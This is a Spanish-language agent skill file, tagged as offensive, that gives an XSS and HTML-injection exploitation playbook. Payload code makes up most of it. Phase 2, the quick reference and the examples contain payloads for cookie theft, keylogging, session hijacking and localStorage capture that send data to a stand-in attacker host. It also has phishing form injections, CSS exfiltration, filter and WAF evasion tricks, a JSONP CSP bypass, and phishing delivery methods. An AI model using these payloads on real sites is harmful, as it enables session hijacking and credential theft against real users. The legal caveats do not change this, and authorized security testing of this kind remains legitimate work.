---
name: xss-html-injection
description: "Realiza evaluaciones exhaustivas de vulnerabilidades de inyección en el lado del cliente para identificar fallos de XSS e inyección HTML. Demuestra técnicas de explotación para el secuestro de sesiones y robo de credenciales, y valida mecanismos de sanitización de entrada y codificación de salida."
risk: offensive
source: community
author: zebbern
date_added: "2026-02-27"
---

# Pruebas de Cross-Site Scripting (XSS) e Inyección HTML

## Propósito
Ejecutar evaluaciones exhaustivas de vulnerabilidades de inyección en el lado del cliente para identificar fallos de XSS e inyección HTML. Este conocimiento permite la detección y explotación sistemática a través de vectores de ataque persistentes (Stored), reflejados (Reflected) y basados en el DOM (DOM-based). Permite demostrar el impacto mediante técnicas de secuestro de sesiones y robo de credenciales, así como validar la eficacia de los mecanismos de sanitización y codificación.

## Entradas / Prerrequisitos
### Acceso Requerido
- URL de la aplicación web objetivo con campos de entrada de usuario.
- Burp Suite o herramientas de desarrollo del navegador para el análisis de peticiones.
- Acceso para crear cuentas de prueba para evaluar XSS persistente.
- Navegador con la consola de JavaScript habilitada.

### Requisitos Técnicos
- Comprensión de la ejecución de JavaScript en el contexto del navegador.
- Conocimiento de la estructura y manipulación del DOM de HTML.
- Familiaridad con las cabeceras de petición/respuesta HTTP.
- Entendimiento de los atributos de cookies y gestión de sesiones.

### Prerrequisitos Legales
- Autorización por escrito para realizar pruebas de seguridad.
- Alcance definido que incluya dominios y funcionalidades permitidas.
- Acuerdo sobre el manejo de cualquier dato de sesión capturado.
- Procedimientos de respuesta ante incidentes establecidos.

## Salidas / Entregables
- Informe de vulnerabilidades XSS/HTMLi con clasificaciones de severidad.
- Payloads de prueba de concepto (PoC) que demuestren el impacto.
- Demostraciones de secuestro de sesión (en entornos controlados).
- Recomendaciones de mitigación, incluyendo configuraciones de CSP.

## Flujo de Trabajo Principal

### Fase 1: Detección de Vulnerabilidades

#### Identificar Puntos de Reflejo de Entrada
Localizar áreas donde la entrada del usuario se refleja en las respuestas:
- Cuadros de búsqueda y parámetros de consulta.
- Campos de perfil de usuario (nombre, biografía, comentarios).
- Fragmentos de URL y valores hash.
- Mensajes de error que muestran la entrada del usuario.
- Campos de formulario con validación solo en el lado del cliente.
- Campos ocultos y parámetros de formulario.
- Cabeceras HTTP (User-Agent, Referer).

#### Pruebas de Detección Básica
Insertar cadenas de prueba para observar el comportamiento de la aplicación:
```html
<!-- Prueba de reflejo básica -->
<test123>

<!-- Prueba de etiqueta script -->
<script>alert('XSS')</script>

<!-- Prueba de manejador de eventos -->
<img src=x onerror=alert('XSS')>

<!-- Prueba basada en SVG -->
<svg onload=alert('XSS')>

<!-- Prueba de evento en body -->
<body onload=alert('XSS')>
```

Monitorear:
- Reflejo de HTML puro sin codificar.
- Codificación parcial (algunos caracteres escapados).
- Ejecución de JavaScript en la consola del navegador.
- Modificaciones del DOM visibles en el inspector.

#### Determinar el tipo de XSS

**Indicadores de XSS Persistente (Stored):**
- La entrada persiste después de refrescar la página.
- Otros usuarios ven el contenido inyectado.
- El contenido se almacena en base de datos o sistema de archivos.

**Indicadores de XSS Reflejado (Reflected):**
- La entrada aparece solo en la respuesta actual.
- Requiere que la víctima haga clic en una URL manipulada.
- No hay persistencia entre sesiones.

**Indicadores de XSS basado en el DOM:**
- La entrada es procesada por JavaScript en el lado del cliente.
- La respuesta del servidor no contiene el payload.
- La explotación ocurre enteramente en el navegador.

### Fase 2: Explotación de XSS Persistente (Stored)

#### Identificar Ubicaciones de Almacenamiento
Objetivos habituales con contenido persistente:
- Secciones de comentarios y foros.
- Perfiles de usuario (nombre, biografía, ubicación).
- Reseñas y valoraciones de productos.
- Mensajes privados y sistemas de chat.
- Metadatos de archivos subidos (nombre, descripción).
- Configuraciones y preferencias del sistema.

#### Crear Payloads Persistentes
```html
<!-- Payload para robo de cookies -->
<script>
document.location='http://atacante.com/steal?c='+document.cookie
</script>

<!-- Inyección de keylogger -->
<script>
document.onkeypress=function(e){
  new Image().src='http://atacante.com/log?k='+e.key;
}
</script>

<!-- Secuestro de sesión -->
<script>
fetch('http://atacante.com/capture',{
  method:'POST',
  body:JSON.stringify({cookies:document.cookie,url:location.href})
})
</script>

<!-- Inyección de formulario de phishing -->
<div id="login">
  <h2>Sesión Expirada - Por favor inicie sesión</h2>
  <form action="http://atacante.com/phish" method="POST">
    Usuario: <input name="user"><br>
    Contraseña: <input type="password" name="pass"><br>
    <input type="submit" value="Login">
  </form>
</div>
```

### Fase 3: Explotación de XSS Reflejado (Reflected)

#### Construir URLs Maliciosas
```text
# Payload reflejado básico
https://objetivo.com/search?q=<script>alert(document.domain)</script>

# Payload codificado en URL
https://objetivo.com/search?q=%3Cscript%3Ealert(1)%3C/script%3E

# Manejador de eventos en parámetro
https://objetivo.com/page?name="><img src=x onerror=alert(1)>

# Basado en fragmento (para DOM XSS)
https://objetivo.com/page#<script>alert(1)</script>
```

#### Métodos de Entrega
- Correos de phishing con enlaces manipulados.
- Distribución de mensajes en redes sociales.
- Acortadores de URL para ocultar el payload.
- Códigos QR que codifican URLs maliciosas.
- Cadenas de redirección a través de dominios de confianza.

### Fase 4: Explotación de XSS basado en el DOM

#### Identificar Sumideros (Sinks) Vulnerables
Localizar funciones de JavaScript que procesan entrada de usuario:
```javascript
document.write()
document.writeln()
element.innerHTML
element.outerHTML
element.insertAdjacentHTML()
eval()
setTimeout()
setInterval()
Function()
location.href
location.assign()
location.replace()
```

#### Identificar Fuentes (Sources)
Localizar dónde entran los datos controlados por el usuario:
```javascript
location.hash
location.search
location.href
document.URL
document.referrer
window.name
postMessage data
localStorage/sessionStorage
```

#### Payloads para DOM XSS
```javascript
// Inyección basada en hash
https://objetivo.com/page#<img src=x onerror=alert(1)>

// Inyección por parámetro (procesada en cliente)
https://objetivo.com/page?default=<script>alert(1)</script>

// Explotación de PostMessage (desde página del atacante)
<iframe src="https://objetivo.com/vulnerable"></iframe>
<script>
  frames[0].postMessage('<img src=x onerror=alert(1)>','*');
</script>
```

### Fase 5: Técnicas de Inyección HTML

#### Inyección HTML Reflejada
Modificar la apariencia de la página sin JavaScript:
```html
<!-- Inyección de contenido -->
<h1>SITIO HACKEADO</h1>

<!-- Secuestro de formulario -->
<form action="http://atacante.com/capture">
  <input name="credentials" placeholder="Ingrese contraseña">
  <button>Enviar</button>
</form>

<!-- Inyección CSS para exfiltración de datos -->
<style>
  input[value^="a"]{background:url(http://atacante.com/a)}
  input[value^="b"]{background:url(http://atacante.com/b)}
</style>

<!-- Inyección de iframe -->
<iframe src="http://atacante.com/phishing" style="position:absolute;top:0;left:0;width:100%;height:100%"></iframe>
```

#### Inyección HTML Persistente
```html
<!-- Disrupción con marquee -->
<marquee>Aviso de Seguridad Importante: ¡Su cuenta está comprometida!</marquee>

<!-- Sobrescritura de estilos -->
<style>body{background:red !important;}</style>

<!-- Contenido oculto con CSS -->
<div style="position:fixed;top:0;left:0;width:100%;background:white;z-index:9999;">
  Formulario de login falso o contenido engañoso aquí
</div>
```

### Fase 6: Técnicas de Evasión de Filtros

#### Variaciones de Etiquetas y Atributos
```html
<!-- Variación de mayúsculas/minúsculas -->
<ScRiPt>alert(1)</sCrIpT>
<IMG SRC=x ONERROR=alert(1)>

<!-- Etiquetas alternativas -->
<svg/onload=alert(1)>
<body/onload=alert(1)>
<marquee/onstart=alert(1)>
<details/open/ontoggle=alert(1)>
<video><source onerror=alert(1)>
<audio src=x onerror=alert(1)>

<!-- Etiquetas malformadas -->
<img src=x onerror=alert(1)//
<img """><script>alert(1)</script>">
```

#### Evasión por Codificación
```html
<!-- Codificación de entidades HTML -->
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>

<!-- Codificación Hexadecimal -->
<img src=x onerror=&#x61;&#x6c;&#x65;&#x72;&#x74;(1)>

<!-- Codificación Unicode -->
<script>\u0061lert(1)</script>

<!-- Codificación mixta -->
<img src=x onerror=\u0061\u006cert(1)>
```

#### Ofuscación de JavaScript
```javascript
// Concatenación de strings
<script>eval('al'+'ert(1)')</script>

// Literales de plantilla
<script>alert`1`</script>

// Ejecución mediante constructor
<script>[].constructor.constructor('alert(1)')()</script>

// Codificación Base64
<script>eval(atob('YWxlcnQoMSk='))</script>

// Sin paréntesis
<script>alert`1`</script>
<script>throw/a]a]/.source+onerror=alert</script>
```

#### Evasión por Espacios y Comentarios
```html
<!-- Inserción de tabuladores/saltos de línea -->
<img src=x	onerror
=alert(1)>

<!-- Comentarios de JavaScript -->
<script>/**/alert(1)/**/</script>

<!-- Comentarios HTML en atributos -->
<img src=x onerror="alert(1)"<!--comentario-->
```

## Referencia Rápida

### Lista de Verificación de Detección XSS
1. Insertar `<script>alert(1)</script>` → Verificar ejecución.
2. Insertar `<img src=x onerror=alert(1)>` → Verificar manejador de eventos.
3. Insertar `"><script>alert(1)</script>` → Probar escape de atributos.
4. Insertar `javascript:alert(1)` → Probar atributos href/src.
5. Revisar manejo de hash en la URL → Potencial XSS en DOM.

### Payloads Comunes de XSS

| Contexto | Payload |
| :--- | :--- |
| Cuerpo HTML | `<script>alert(1)</script>` |
| Atributo HTML | `"><script>alert(1)</script>` |
| String JavaScript | `';alert(1)//` |
| Plantilla JavaScript | `${alert(1)}` |
| Atributo URL | `javascript:alert(1)` |
| Contexto CSS | `</style><script>alert(1)</script>` |
| Contexto SVG | `<svg onload=alert(1)>` |

### Payload para Robo de Cookies
```javascript
<script>
  new Image().src='http://atacante.com/c='+btoa(document.cookie);
</script>
```

### Plantilla de Secuestro de Sesión
```javascript
<script>
fetch('https://atacante.com/log',{
  method:'POST',
  mode:'no-cors',
  body:JSON.stringify({
    cookies:document.cookie,
    localStorage:JSON.stringify(localStorage),
    url:location.href
  })
});
</script>
```

## Restricciones y Salvaguardas

### Límites Operacionales
- Nunca inyectar payloads que puedan causar daños en sistemas de producción.
- Limitar la captura de cookies/sesiones solo para fines de demostración.
- Evitar payloads que puedan propagarse a usuarios no previstos (comportamiento de gusano).
- No exfiltrar datos reales de usuarios más allá de lo necesario para el alcance de la prueba.

### Limitaciones Técnicas
- Content Security Policy (CSP) puede bloquear scripts inline.
- Las cookies `HttpOnly` impiden el acceso mediante JavaScript.
- Los atributos `SameSite` en las cookies limitan los ataques cross-origin.
- Los frameworks modernos a menudo auto-escapan las salidas.

### Requisitos Legales y Éticos
- Se requiere autorización por escrito antes de realizar pruebas.
- Informar de vulnerabilidades XSS críticas de inmediato.
- Manejar las credenciales capturadas según los acuerdos de protección de datos.
- No utilizar las vulnerabilidades descubiertas para accesos no autorizados.

## Ejemplos

### Ejemplo 1: XSS Persistente en Sección de Comentarios
**Escenario**: Una función de comentarios de blog vulnerable a XSS almacenado.

**Detección**:
```http
POST /api/comments
Content-Type: application/json

{"body": "<script>alert('XSS')</script>", "postId": 123}
```
**Observación**: El comentario se renderiza y el script se ejecuta para todos los visitantes.

**Payload de Explotación**:
```html
<script>
  var i = new Image();
  i.src = 'https://atacante.com/steal?cookie=' + encodeURIComponent(document.cookie);
</script>
```
**Resultado**: Cada usuario que visualiza el comentario envía su cookie de sesión al servidor del atacante.

### Ejemplo 2: XSS Reflejado en Parámetro de Búsqueda
**Escenario**: La página de resultados de búsqueda refleja la consulta sin codificar.

**URL Vulnerable**: `https://tienda.ejemplo.com/search?q=test`

**Prueba de Detección**:
`https://tienda.ejemplo.com/search?q=<script>alert(document.domain)</script>`

**URL de Ataque Manipulada**:
`https://tienda.ejemplo.com/search?q=%3Cimg%20src=x%20onerror=%22fetch('https://atacante.com/log?c='+document.cookie)%22%3E`

**Entrega**: La URL se envía mediante un correo de phishing al usuario objetivo.

### Ejemplo 3: XSS basado en el DOM mediante Hash
**Escenario**: JavaScript lee el fragmento de la URL (hash) e inserta el valor en el DOM.

**Código Vulnerable**:
```javascript
document.getElementById('welcome').innerHTML = 'Hola, ' + location.hash.slice(1);
```

**URL de Ataque**:
`https://app.ejemplo.com/dashboard#<img src=x onerror=alert(document.cookie)>`

**Resultado**: El script se ejecuta enteramente en el lado del cliente; el payload nunca toca el servidor.

### Ejemplo 4: Bypass de CSP mediante JSONP
**Escenario**: El sitio tiene CSP pero permite un CDN de confianza.

**Cabecera CSP**: `Content-Security-Policy: script-src 'self' https://cdn.confiable.com`

**Evasión**: Encontrar un endpoint JSONP en el dominio permitido:
```html
<script src="https://cdn.confiable.com/api/jsonp?callback=alert"></script>
```

**Resultado**: El CSP se evade utilizando una fuente de script permitida.

## Solución de Problemas

| Problema | Soluciones |
| :--- | :--- |
| El script no se ejecuta | Verificar bloqueo por CSP; validar codificación; probar manejadores de eventos (`img`, `svg onerror`); confirmar JS habilitado. |
| El payload aparece pero no se ejecuta | Salir del contexto del atributo con `"` o `'`; revisar si está dentro de un comentario; probar diferentes contextos. |
| Cookies no accesibles | Verificar el flag `HttpOnly`; probar `localStorage`/`sessionStorage`; usar modo `no-cors`. |
| El CSP bloquea los payloads | Buscar JSONP en dominios permitidos; revisar `unsafe-inline`; probar evasión de `base-uri`. |
| El WAF bloquea las peticiones | Usar variaciones de codificación; fragmentar el payload; usar bytes nulos; variaciones de mayúsculas. |

## Cuándo usar
Esta skill debe utilizarse para ejecutar el flujo de trabajo o las acciones descritas en la descripción general cuando se identifiquen posibles vectores de inyección en una aplicación web.
